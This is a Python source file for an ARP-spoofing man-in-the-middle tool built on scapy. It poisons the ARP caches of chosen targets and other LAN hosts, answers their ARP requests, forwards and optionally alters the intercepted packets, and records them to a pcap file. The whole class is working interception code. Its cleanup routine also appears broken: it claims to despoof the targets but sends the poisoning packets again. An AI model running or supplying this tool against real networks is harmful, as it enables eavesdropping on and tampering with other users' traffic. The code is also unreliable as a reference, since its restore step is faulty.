from abc import ABC

from logger import logger
from scapy import all as scapy
from scapy.interfaces import NetworkInterface
from scapy.packet import Packet
from scapy.route import Route

from common.filters import ARP_REQUEST_BPF
from common.types import IPAddress, ARPCache, MACAddress
from network_entity.ActiveNetworkEntity import ActiveNetworkEntity


class Spoofer(ActiveNetworkEntity, ABC):

    def __init__(self, interface: NetworkInterface = None, route: Route = None, output_file=None):
        super(Spoofer, self).__init__(interface=interface, route=route)

        self._targets: ARPCache = {}
        self.__captured_packets: list[Packet] = []
        self.__output_file = output_file

    def add_target(self, target_ip: IPAddress):
        logger.info(f"Adding target {target_ip} ...")
        self._targets[target_ip] = self._query_arp_cache(target_ip)
        logger.info(f"Target {target_ip} added.")

    def spoof_once(self, is_cleanup=False):
        """Spoof all connections of every spoofing target."""
        packets = []
        for target in self._targets:
            for lan_entity in self.lan_entities:
                if target != lan_entity and self.ip != lan_entity:
                    packets.append(self.__build_spoofing_packet(spoofed_ip=target,
                                                                target_ip=lan_entity,
                                                                spoofed_mac=self._query_arp_cache(
                                                                    target) if is_cleanup else None))
                    packets.append(self.__build_spoofing_packet(spoofed_ip=lan_entity,
                                                                target_ip=target,
                                                                spoofed_mac=self._query_arp_cache(
                                                                    lan_entity) if is_cleanup else None))
        scapy.sendp(packets,
                    iface=self.interface,
                    count=2)

    @property
    def sniff_filter(self) -> str:
        targets_bpf = " or ".join((f"host {ip}" for ip in self._targets))
        return f"({targets_bpf}) and ({ARP_REQUEST_BPF} or not (broadcast or multicast)) and not host {self.ip} and not ether src {self.mac}"

    def _handle_sniffed_packet(self, packet: Packet):
        if packet.haslayer('ARP'):
            self.__handle_arp_requests(packet)
        else:
            self.__handle_misdirected_packet(packet)
            if self.__output_file:
                self.__captured_packets.append(packet)

    def _pre_sniff(self):
        logger.info(f"Spoofing once targets: {self._targets.keys()}")
        self.spoof_once()
        logger.info("Targets spoofed!")

    def _post_sniff(self):
        logger.info(f"Cleaning up spoof of targets: {self._targets.keys()}")
        self.spoof_once()
        logger.info("Targets despoofed!")
        if self.__output_file:
            logger.info(f"Saving sniffed packets to {self.__output_file}")
            scapy.wrpcap(self.__output_file, self.__captured_packets)
            logger.info(f"Sniffed packets saved to {self.__output_file}")

    def __build_spoofing_packet(self, spoofed_ip: IPAddress, target_ip: IPAddress,
                                target_mac: MACAddress = None, spoofed_mac: MACAddress = None) -> scapy.packet.Packet:
        target_mac = target_mac or self._query_arp_cache(target_ip)
        spoofed_mac = spoofed_mac or self.mac
        return scapy.Ether(
            dst=target_mac,
            src=spoofed_mac
        ) / scapy.ARP(
            op="is-at",
            psrc=spoofed_ip,
            pdst=target_ip,
            hwsrc=spoofed_mac,
            hwdst=target_mac
        )

    def __get_forward_destination_mac(self, received_packet: Packet) -> MACAddress:
        """Get the intended MAC destination of a packet to forward."""
        next_hop = self.get_next_hop(received_packet.getlayer('IP').dst)
        if next_hop == self.gateway:
            dst_mac = self._query_arp_cache(self.gateway)
        elif next_hop == "0.0.0.0":
            dst_mac = self._query_arp_cache(received_packet.getlayer('IP').dst)
        else:
            dst_mac = self._query_arp_cache(next_hop)

        return dst_mac

    def __handle_misdirected_packet(self, received_packet: Packet):
        """Forward a packet destined to its true destination."""
        forwarded_packet = received_packet.copy()
        forwarded_packet.getlayer('Ether').src = self.mac
        forwarded_packet.getlayer('Ether').dst = self.__get_forward_destination_mac(received_packet)

        # Apply changes if needed.
        for mangler in self._mangle_filters:
            forwarded_packet = mangler(forwarded_packet) or forwarded_packet

        scapy.sendp(forwarded_packet, iface=self.interface)

    def __handle_arp_requests(self, recieved_packet: Packet):
        response = self.__build_spoofing_packet(spoofed_ip=recieved_packet.getlayer("ARP").pdst,
                                                target_ip=recieved_packet.getlayer("ARP").psrc,
                                                target_mac=recieved_packet.getlayer("ARP").hwsrc)
        scapy.sendp(response, iface=self.interface, count=10)

    @property
    def _mangle_filters(self):
        """A list of functions that gets Packet and return Packet."""
        return []
